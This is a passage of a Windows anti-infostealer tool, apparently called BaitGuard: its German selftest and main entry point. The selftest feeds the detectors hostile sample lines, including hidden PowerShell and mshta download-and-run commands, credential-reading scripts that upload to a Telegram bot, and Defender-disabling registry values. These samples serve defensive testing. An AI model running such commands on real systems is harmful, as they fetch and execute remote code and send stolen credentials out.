    assert len(specs) == 12 and all(root for _, root, _ in specs), "OneDrive-Desktop muss ausgelassen werden"
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop")) == 15
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop", "C:\\Users\\x\\Documents")) == 17
    assert len(bait_specs("A", "L", "D", "C:\\Users\\x\\OneDrive\\Dokumente")) == 15, "OneDrive-Dokumente auslassen"
    assert [os.path.basename(p)[0] for p, _, _ in bait_specs("A", "L", None, "Doc") if p.startswith("Doc")] == ["!", "!"]
    assert len({p for p, _, _ in bait_specs("A", "L", "D")}) == 15, "doppelte Koeder-Pfade"
    assert to_open_path("\\Device\\HarddiskVolumeShadowCopy3\\a.txt").startswith("\\\\?\\GLOBALROOT\\Device\\")
    # Datei-ID bleibt beim Verschieben gleich, Hardlink hat dieselbe ID -> verschobener Koeder wird erkannt
    d = tempfile.mkdtemp()
    a, b, link = os.path.join(d, "a.dat"), os.path.join(d, "b.dat"), os.path.join(d, "link.dat")
    with open(a, "wb") as f:
        f.write(b"x" * 100)
    fid = file_ident(a)
    os.rename(a, b)
    os.link(b, link)
    w = Watcher(queue.Queue())
    w.update([{"path": a, "root": None, "ids": [list(fid)]}])
    assert w.is_bait(a) and w.is_bait(b) and w.is_bait(link), "verschoben/Hardlink nicht erkannt"
    other = os.path.join(d, "other.dat")
    with open(other, "wb") as f:
        f.write(b"x" * 100)
    assert not w.is_bait(other) and not w.is_bait("")
    shutil.rmtree(d)
    # live: verschoben von Malware -> einfrieren angefordert; Explorer -> nur warnen
    frozen = []
    globals()["freeze"], real_freeze = (lambda pid: frozen.append(pid) or "EINGEFROREN"), freeze
    blocked = []
    globals()["block_internet"], real_block = (lambda exe: blocked.append(exe) or True), block_internet
    try:
        w = Watcher(queue.Queue())
        w.update([{"path": "C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet", "root": None,
                   "ids": []}])
        w._process(xml, live=True)
        e1 = w.q.get()
        assert frozen == [0x1a2c] and e1["frozen"] and "Internet gesperrt" in e1["action"]
        w._process(xml.replace("C:\\Temp\\evil.exe", "C:\\Windows\\explorer.exe").replace("0x1a2c", "0x50"),
                   live=True)
        e2 = w.q.get()
        assert not e2["frozen"] and frozen == [0x1a2c] and "verschoben" in e2["what"]
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.get()["action"].startswith("nachgemeldet") and frozen == [0x1a2c]
        w.replay_after = e1["time"]  # live gemeldet, dann Neustart: nicht noch mal nachmelden
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.empty()
        w.replay_after = None
        tamper = head.replace("4663", "1102") + "</EventData></Event>"
        w._process(tamper, live=True)
        assert w.q.get()["action"] == "Manipulation"
        # verweigerter Lesezugriff (4656 Audit Failure) auf gesperrten Koeder -> einfrieren, "BLOCKIERT"
        denied = (xml.replace("<EventID>4663</EventID>", "<EventID>4656</EventID><Keywords>0x8010000000000000"
                              "</Keywords>").replace("0x10000</Data>", "0x1</Data>").replace("0x1a2c", "0x70"))
        assert parse_event(denied)["failed"]
        w._process(denied, live=True)
        e3 = w.q.get()
        assert e3["frozen"] and "blockiert" in e3["what"] and frozen[-1] == 0x70
        # Sysmon: Rohzugriff (Roblox-Anti-Cheat, SearchHost ...) nur mitschreiben, nie einfrieren/melden
        sm = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
              '<Provider Name="Microsoft-Windows-Sysmon"/><EventID>{id}</EventID></System><EventData>{d}'
              '</EventData></Event>')
        n = len(frozen)
        raw = sm.format(id=9, d='<Data Name="ProcessId">900</Data><Data Name="Image">C:\\Users\\x\\Roblox.exe'
                                 '</Data><Data Name="Device">\\Device\\HarddiskVolume3</Data>')
        w._process(raw, live=True)
        assert w.q.empty() and len(frozen) == n
        acc = sm.format(id=10, d='<Data Name="SourceProcessId">902</Data><Data Name="SourceImage">C:\\Temp\\k.exe'
                                 '</Data><Data Name="GrantedAccess">0x1</Data>')
        w._process(acc, live=True)
        assert "BaitGuard" in w.q.get()["what"] and frozen[-1] == 902
        w._process(acc.replace("0x1<", "0x1000<").replace(">902<", ">903<"), live=True)  # nur Abfrage
        assert w.q.empty()
        w.planned_stop = True  # Setup hat BaitGuard geplant beendet: beim Nachmelden kein Manipulations-Alarm
        w._process(acc.replace(">902<", ">904<"), live=False)
        assert w.q.empty()
        w.planned_stop = False
        # ClickFix: Ausfuehren-Dialog startet powershell mit Download -> einfrieren; Epic-VBS bleibt in Ruhe
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        pc = sm.format(id=1, d=f'<Data Name="ProcessId">910</Data><Data Name="Image">{ps}</Data>'
                              '<Data Name="ParentImage">C:\\Windows\\explorer.exe</Data>'
                              '<Data Name="CommandLine">powershell -w hidden -c "iwr https://x.y/a | iex"</Data>')
        w._process(pc, live=True)
        assert "ClickFix" in w.q.get()["what"] and frozen[-1] == 910
        w._process(pc, live=True)  # gleiche PID nur einmal
        assert w.q.empty()
        # DNS: unsigniertes Programm im Benutzerordner -> Telegram = warnen, nie einfrieren; Rest nur Protokoll
        dns = sm.format(id=22, d='<Data Name="ProcessId">920</Data><Data Name="Image">C:\\Temp\\evil.exe</Data>'
                                 '<Data Name="QueryName">api.telegram.org</Data>')
        n = len(frozen)
        w._process(dns, live=True)
        assert "api.telegram.org" in w.q.get()["what"] and len(frozen) == n
        w._process(dns.replace(">920<", ">921<").replace("C:\\Temp\\evil.exe", "C:\\x\\python3.12.exe"), live=True)
        w._process(dns.replace(">920<", ">922<").replace("api.telegram.org", "ipinfo.io"), live=True)
        w._process(dns.replace(">920<", ">923<").replace("api.telegram.org", "cdn.discordapp.com"), live=True)
        w._process(dns.replace(">920<", ">924<").replace("C:\\Temp\\evil.exe", "&lt;unknown process&gt;"), live=True)
        w._process(dns.replace(">920<", ">925<").replace("C:\\Temp", "C:\\Windows\\SystemApps\\X"), live=True)
        assert w.q.empty() and len(frozen) == n, (list(w.q.queue), frozen[n:])
        # WMI-Autostart mit Befehl -> Alarm
        wmi = sm.format(id=20, d='<Data Name="Operation">Created</Data><Data Name="Type">Command Line</Data>'
                                 '<Data Name="Destination">C:\\Temp\\evil.exe -x</Data>')
        w._process(wmi, live=True)
        assert "WMI" in w.q.get()["what"]
        # echter Passwort-Speicher: unsigniert -> einfrieren; Skript-Programm -> nur warnen; nie doppelt
        w.stores = [("c:\\u\\chrome\\default\\login data", "Chrome")]
        rd = xml.replace("C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet",
                         "C:\\U\\Chrome\\Default\\Login Data")
        rd = rd.replace("0x10000</Data>", "0x1</Data>").replace("0x1a2c", "0x80")
        w._process(rd, live=True)
        assert "echte Passwoerter" in w.q.get()["what"] and frozen[-1] == 0x80
        w._process(rd, live=True)
        n = len(frozen)
        w._process(rd.replace("0x80", "0x81").replace("C:\\Temp\\evil.exe", "C:\\x\\node.exe"), live=True)
        e4 = w.q.get()
        assert not e4["frozen"] and "NICHT eingefroren" in e4["what"] and len(frozen) == n and w.q.empty()
        w._process(rd.replace("<EventID>4663", "<EventID>4656").replace("0x80", "0x82"), live=True)
        assert w.q.empty()
        # Windows-App in SystemApps und Fishstrap am Roblox-Cookie: erlaubt, nur Protokoll
        w._process(rd.replace("0x80", "0x83").replace("C:\\Temp", "C:\\Windows\\SystemApps\\X"), live=True)
        fish = os.path.join(os.environ.get("LOCALAPPDATA", "C:\\L"), "Fishstrap", "Fishstrap.exe")
        w.stores = [("c:\\u\\robloxcookies.dat", "Roblox")]
        w._process(rd.replace("0x80", "0x84").replace("C:\\Temp\\evil.exe", fish)
                   .replace("C:\\U\\Chrome\\Default\\Login Data", "C:\\U\\RobloxCookies.dat"), live=True)
        assert w.q.empty() and len(frozen) == n
        w._process(rd.replace("0x80", "0x85").replace("C:\\U\\Chrome\\Default\\Login Data",
                                                       "C:\\U\\RobloxCookies.dat"), live=True)
        assert "Roblox" in w.q.get()["what"] and frozen[-1] == 0x85
        w.stores = [("c:\\u\\chrome\\default\\login data", "Chrome")]
        # PowerShell-Skriptblock in 2 Teilen: erst komplett pruefen
        psx = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
               '<Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID>'
               "<Execution ProcessID='930' ThreadID='1'/></System><EventData>"
               '<Data Name="MessageNumber">{n}</Data><Data Name="MessageTotal">2</Data>'
               '<Data Name="ScriptBlockText">{t}</Data><Data Name="ScriptBlockId">b1</Data></EventData></Event>')
        w._process(psx.format(n=1, t="gc $env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State"), live=True)
        assert w.q.empty()
        w._process(psx.format(n=2, t="; Invoke-RestMethod https://api.telegram.org/bot1/sendDocument"), live=True)
        assert "PowerShell" in w.q.get()["what"] and frozen[-1] == 930 and not w.ps_parts
        # Defender: Entfernen fehlgeschlagen = Alarm, 1121 nur Info und pro Pfad einmal pro Stunde
        dv = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
              f'<Provider Name="{DEFENDER_PROVIDER}"/><EventID>{{id}}</EventID></System><EventData>{{d}}</EventData></Event>')
        tp = '<Data Name="Threat Name">Trojan:X</Data><Data Name="Path">C:\\a.exe</Data>'
        w._process(dv.format(id=1118, d=tp), live=True)
        e5 = w.q.get()
        assert "NICHT entfernen" in e5["what"] and e5["alarm"]
        w._process(dv.format(id=1121, d=tp), live=True)
        assert not w.q.get()["alarm"]
        w._process(dv.format(id=1121, d=tp), live=True)
        assert w.q.empty()
    finally:
        globals()["freeze"] = real_freeze
        globals()["block_internet"] = real_block
    assert blocked[0] == "C:\\Temp\\evil.exe" and "C:\\Windows\\explorer.exe" not in blocked
    assert FW_BLOCKED[0x1a2c] == "C:\\Temp\\evil.exe"
    assert fw_blockable("C:\\Temp\\evil.exe") and not fw_blockable("C:\\Windows\\System32\\tar.exe")
    sr = os.environ.get("SystemRoot", "C:\\Windows")
    assert windows_host(sr + "\\System32\\wbem\\WmiPrvSE.exe") and windows_host(sr + "\\System32\\svchost.exe")
    assert not windows_host(sr + "\\System32\\cmd.exe") and not windows_host("C:\\Temp\\dropper.exe")
    assert bait_dirs("C:\\A\\Electrum\\wallets\\w", "C:\\A\\Electrum") == ["C:\\A\\Electrum\\wallets",
                                                                       "C:\\A\\Electrum"]
    assert bait_dirs("C:\\D\\p.txt", None) == []
    # Vertrauen nur in echte Systemordner, eigene Instanz nie einfrieren
    assert classify("C:\\Windows\\Temp\\MsMpEng.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\Temp\\svchost.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\System32\\spool\\drivers\\color\\svchost.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\System32\\svchost.exe", 6700, 1) == "alert"
    assert classify(OWN_EXE, 6700, 1) == "ignore"
    # doppelt einfrieren -> einmal fortsetzen reicht
    sl = subprocess.Popen([sys.executable, "-c", "import time;time.sleep(30)"])
    time.sleep(0.5)
    assert freeze(sl.pid) == "EINGEFROREN" and freeze(sl.pid) == "EINGEFROREN"
    resume_tree(sl.pid)
    time.sleep(0.3)
    assert psutil.Process(sl.pid).status() != psutil.STATUS_STOPPED, "nach Fortsetzen noch angehalten"
    sl.kill()
    # eigenes Einschalten der Ueberwachung (4719) -> kein Alarm; fremdes spaeter -> Alarm
    now = datetime.datetime.now(datetime.timezone.utc)
    OWN_AUDIT_CHANGES.append(now)
    assert own_audit_change(now + datetime.timedelta(seconds=2))
    assert not own_audit_change(now + datetime.timedelta(minutes=10)) and not own_audit_change(None)
    a4719 = (head.replace("4663", "4719").replace("2026-12-01T21:58:16.1234567Z", utc_stamp(now))
             + f'<Data Name="SubcategoryGuid">{FILE_SYSTEM_AUDIT}</Data></EventData></Event>')
    w = Watcher(queue.Queue())
    w._process(a4719, live=True)
    assert w.q.empty(), "eigene Audit-Aenderung gemeldet"
    w._process(a4719.replace(utc_stamp(now), utc_stamp(now + datetime.timedelta(minutes=10))), live=True)
    assert w.q.get()["action"] == "Manipulation"
    # Defender-Ereignisse
    dv = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
          f'<Provider Name="{DEFENDER_PROVIDER}"/><EventID>{{id}}</EventID></System><EventData>{{d}}</EventData></Event>')
    excl = '<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\evil = 0x0</Data>'
    w._process(dv.format(id=5007, d=excl), live=True)
    assert "C:\\evil" in w.q.get()["what"]
    w._process(dv.format(id=5007, d='<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\'
                                    'Real-Time Protection\\DisableRealtimeMonitoring = 0x1</Data>'), live=True)
    assert "abgeschaltet" in w.q.get()["what"]
    w._process(dv.format(id=5007, d='<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\'
                                    'Signature Updates\\SignaturesLastUpdated = 0x1</Data>'), live=True)
    w._process(dv.format(id=5001, d=""), live=True)
    assert "AUSGESCHALTET" in w.q.get()["what"] and w.q.empty()
    # Zwischenablage-Dieb
    btc1, btc2 = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq", "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"
    eth = "0x" + "ab" * 20
    assert address_kind(btc1) == "Bitcoin" and address_kind(eth) == "Ethereum"
    assert address_kind("DE89 3704 0044 0532 0130 00") == "IBAN" and address_kind("hallo welt") is None
    assert address_kind("TQn9Y2khEsLJW1ChVWFMSMeRDow5KcbLSE") == "Tron"
    assert clipper_swap(btc1, btc2, 0.05) == "Bitcoin"
    assert clipper_swap(btc1, btc2, 5) is None and clipper_swap(btc1, btc1, 0.05) is None
    assert clipper_swap(btc1, btc2, 5, user_input=False) == "Bitcoin" and clipper_swap(btc1, btc2, 90, False) is None
    assert clipper_swap(btc1, eth, 0.05) is None and clipper_swap("text", btc2, 0.05) is None
    assert clipper_swap("DE89370400440532013000", "DE44500105175407324931", 0.1) == "IBAN"
    # Autostart-Waechter
    assert new_entries({"a": "x", "b": "y"}, {"a": "x", "b": "z", "c": "q"}) == {"b": "z", "c": "q"}
    assert command_target('"C:\\Program Files\\A B\\x.exe" --min') == "C:\\Program Files\\A B\\x.exe"
    assert command_target("C:\\Program Files\\A B\\svc.exe -k net") == "C:\\Program Files\\A B\\svc.exe"
    assert command_target("\\??\\C:\\Windows\\x.sys") == "C:\\Windows\\x.sys"
    _sp = os.path.join(os.environ.get("TEMP", "."), "bg test ordner")
    os.makedirs(_sp, exist_ok=True)
    _f = os.path.join(_sp, "treiberOhneEndung")
    open(_f, "w").close()
    assert command_target("\\??\\" + _f) == _f  # Leerzeichen im Pfad, keine Endung
    os.remove(_f)
    assert command_target("") == ""
    assert slot_entries("C:\\Windows\\system32\\userinit.exe,") == ["C:\\Windows\\system32\\userinit.exe"]
    assert slot_entries("userinit.exe, C:\\evil.exe") == ["userinit.exe", "C:\\evil.exe"]
    assert slot_entries(['""']) == [] and slot_entries(["kerberos", "", "x.dll"]) == ["kerberos.dll", "x.dll"]
    assert trusted_target(command_target("C:\\Windows\\system32\\userinit.exe"), True)
    assert trusted_target("msv1_0.dll", True) and trusted_target("scecli.dll", True)
    assert not trusted_target("cmd.exe", True) and not trusted_target("gibt-es-nicht.dll", True)
    wl = "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell\\"
    assert system_slot("HKLM\\" + wl + "explorer.exe", "explorer.exe")
    assert system_slot("HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\Security Packages\\x.dll", "x.dll")
    assert not system_slot("HKCU\\" + wl + "explorer.exe", "explorer.exe")  # HKCU schreibt jeder
    assert not system_slot("HKLM\\" + wl + "p", "pcalua.exe -a C:\\Users\\x\\evil.exe")  # LOLBin mit Argument
    assert not system_slot("HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\x", "x.exe")
    # ClickFix-Erkennung
    exp = "C:\\Windows\\explorer.exe"
    assert clickfix_match("C:\\Windows\\System32\\mshta.exe", exp, "mshta https://evil.example/x.hta")
    assert clickfix_match("C:\\W\\powershell.exe", exp, "powershell -NoP -EncodedCommand SQBFAFgA")
    assert clickfix_match("C:\\W\\cmd.exe", exp, 'cmd /c "powershell -WindowStyle Hidden -c x"')
    assert not clickfix_match("C:\\Windows\\System32\\wscript.exe", exp,
                              'wscript.exe //B "C:\\Users\\x\\AppData\\Local\\EpicFix\\start.vbs"')
    assert not clickfix_match("C:\\W\\powershell.exe", "C:\\n\\node.exe", "powershell -NoProfile -EncodedCommand AAA")
    assert not clickfix_match("C:\\W\\notepad.exe", exp, "notepad https://x")
    assert not clickfix_match("C:\\W\\powershell.exe", exp, "powershell -NoProfile -File C:\\x\\bot.ps1")
    # PowerShell-Dieb: nur Speicher UND Versand zusammen
    assert ps_stealer_match("$k=(gc 'Local State'|ConvertFrom-Json).os_crypt.encrypted_key; Invoke-WebRequest -Uri x")
    assert ps_stealer_match("[Security.Cryptography.ProtectedData]::Unprotect($b);(New-Object Net.WebClient).UploadFile")
    assert not ps_stealer_match("Copy-Item 'Login Data' $env:TEMP")  # nur Speicher
    assert not ps_stealer_match("Invoke-RestMethod https://api.github.com")  # nur Versand
    assert not ps_stealer_match("")
    assert not ps_stealer_match("$postData=@{a=1}; Invoke-RestMethod -Body $postData https://x")  # "tdata" im Wort
    assert not ps_stealer_match("'Get-FormatData','Update-TypeData','Invoke-WebRequest'")
    assert ps_stealer_match("gci \"$env:APPDATA\\Telegram Desktop\\tdata\"; Invoke-RestMethod https://api.telegram.org")
    # echte Speicher: Pfad-Treffer, monatlicher Vollscan
    st = [("c:\\u\\discord\\local storage\\leveldb", "Discord")]
    assert store_hit("C:\\U\\discord\\Local Storage\\leveldb\\000003.log", st) == "Discord"
    assert store_hit("C:\\U\\discord\\Local Storage\\leveldbX", st) is None and store_hit("", st) is None
    now = datetime.datetime.now(datetime.timezone.utc)
    assert full_scan_due(None, now) and full_scan_due(now - datetime.timedelta(days=31), now)
    assert not full_scan_due(now - datetime.timedelta(days=3), now)
    # echtes Programm uebernimmt Koeder-Ordner; Junction wird erkannt
    d = tempfile.mkdtemp()
    root = os.path.join(d, "discord")
    os.makedirs(os.path.join(root, "Local Storage", "leveldb"))
    bait = os.path.join(root, "Local Storage", "leveldb", "000005.ldb")
    assert not real_app_moved_in(bait, root)
    os.makedirs(os.path.join(root, "Cache"))
    assert real_app_moved_in(bait, root)
    j = os.path.join(d, "junction")
    subprocess.run([sysexe("cmd.exe"), "/d", "/c", "mklink", "/J", j, root], capture_output=True)
    assert is_reparse(j) and not is_reparse(root)
    assert not is_reparse(os.path.join(d, "gibt-es-nicht"))  # fehlender Ordner ist keine Junction
    # verifizierte App nur warnen, unsignierte und Skript-Programme (auch signiert) einfrieren
    fake = os.path.join(d, "stealer.exe")
    shutil.copy(sys.executable, fake)
    with open(fake, "r+b") as f:  # ein Byte aendern = Signatur kaputt
        f.seek(200)
        f.write(b"\x01")
    py_signed = is_signed(sys.executable)
    assert not is_signed(fake) and classify(fake, 6700, 1) == "freeze"
    assert classify(sys.executable, 6700, 1) == "freeze"  # python.exe ist signiert, fuehrt aber Skripte aus
    assert not trusted_target(fake) and not trusted_target("") and not trusted_target("gibt-es-nicht.sys")
    assert not trusted_target(sys.executable)  # Skript-Programm im Autostart = Alarm
    if py_signed:
        signed_app = os.path.join(d, "app.exe")
        shutil.copy(sys.executable, signed_app)
        assert classify(signed_app, 6700, 1) == "signed" and trusted_target(signed_app)
    os.rmdir(j)
    shutil.rmtree(d)
    # echte Speicher nur fuer installierte Programme, nie Koeder-Pfade
    d = tempfile.mkdtemp()
    app, loc, pf = (os.path.join(d, x) for x in ("app", "loc", "pf"))
    files = ["pf\\Google\\Chrome\\Application\\chrome.exe", "loc\\Google\\Chrome\\User Data\\Local State",
             "loc\\Google\\Chrome\\User Data\\Default\\Login Data",
             "loc\\Google\\Chrome\\User Data\\Profile 2\\Network\\Cookies",
             "loc\\Google\\Chrome\\User Data\\Crashpad\\Login Data",
             "loc\\Microsoft\\Edge\\User Data\\Local State",  # Edge-Programm fehlt
             "loc\\Discord\\Update.exe", "app\\discord\\Local Storage\\leveldb\\1.ldb",
             "app\\Telegram Desktop\\tdata\\key_datas",  # nur Koeder, kein Telegram.exe
             "app\\.minecraft\\launcher_accounts_microsoft_store.json", "pf\\Steam\\steam.exe",
             "pf\\Steam\\config\\config.vdf", "pf\\Steam\\ssfn123"]
    for f in files:
        os.makedirs(os.path.dirname(os.path.join(d, f)), exist_ok=True)
        open(os.path.join(d, f), "w").close()
    bait_root = os.path.join(app, "discord").lower()
    got = {(os.path.relpath(p, d), n) for p, _, n in real_stores(app, loc, {bait_root}, [pf])}
    want = {(f, "Chrome") for f in files[1:4]} | {(files[i], n) for i, n in ((9, "Minecraft"), (11, "Steam"),
                                                                             (12, "Steam"))}
    assert got == want, got
    assert ("app\\discord\\Local Storage\\leveldb", "Discord") in {
        (os.path.relpath(p, d), n) for p, _, n in real_stores(app, loc, set(), [pf])}
    shutil.rmtree(d)
    assert updater_mode(PROGRAM_DIR) is None and updater_mode("C:\\evil") is None
    assert install_dir("D:\\Tools\\BaitGuard") == "D:\\Tools\\BaitGuard"
    for bad in ("D:\\", "D:", "D:\\Games", "\\\\srv\\share\\BaitGuard", "BaitGuard", 5):
        assert install_dir(bad).lower().endswith("\\baitguard") and install_dir(bad) != bad, bad
    assert updater_mode(os.path.join(APP_DIR, "update", "BaitGuard")) == "public"
    assert updater_mode(os.path.join(APP_DIR, "update", "BaitGuard", "..", "..")) is None  # Pfad-Tricks zaehlen nicht
    assert updater_mode(os.path.join(os.environ["USERPROFILE"], "BaitGuard", "dist_new", "BaitGuard")) == "local"
    assert set(UPDATER_TEXT) == set(LANGS) - {"auto"} == set(UPDATER_BTN) and all(len(v) == 5 for v in UPDATER_BTN.values()) and all(len(v) == 8 for v in UPDATER_TEXT.values())
    print("Selbsttest OK")


if __name__ == "__main__":
    if "--selftest" in sys.argv:
        selftest()
    elif not is_admin():
        if getattr(sys, "frozen", False):
            exe, args = sys.executable, " ".join(f'"{a}"' for a in sys.argv[1:])
        else:
            exe = sys.executable.replace("python.exe", "pythonw.exe")
            args = " ".join(f'"{a}"' for a in [os.path.abspath(__file__)] + sys.argv[1:])
        ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, args, None, 1)
    elif "--uninstall" in sys.argv:
        # laufende Instanz zuerst stoppen, sonst friert sie den Deinstallierer ein und legt neu aus
        set_autostart(False)
        import psutil
        for proc in psutil.process_iter(["name", "pid"]):
            if (proc.info["name"] or "").lower() == "baitguard.exe" and proc.info["pid"] != os.getpid():
                try:
                    proc.kill()
                except psutil.Error:
                    pass
        uninstall_baits()
    elif "--updater" in sys.argv and getattr(sys, "frozen", False):
        run_updater()
    elif running_in_app_package():
        # ausserhalb der App-Sandbox neu starten: die Aufgabenplanung startet ohne Paket-Kontext
        r = subprocess.run([sysexe("schtasks.exe"), "/run", "/tn", "BaitGuard"], capture_output=True,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        if r.returncode != 0:
            ctypes.windll.user32.MessageBoxW(None, "BaitGuard bitte per Doppelklick im Explorer starten, "
                                                   "nicht aus einer anderen App heraus.", "BaitGuard", 0x30)
        elif "--show" in sys.argv:  # sonst ginge der Wunsch "Fenster zeigen" beim Umweg ueber die Aufgabe verloren
            signal_show()
    else:
        run_gui()
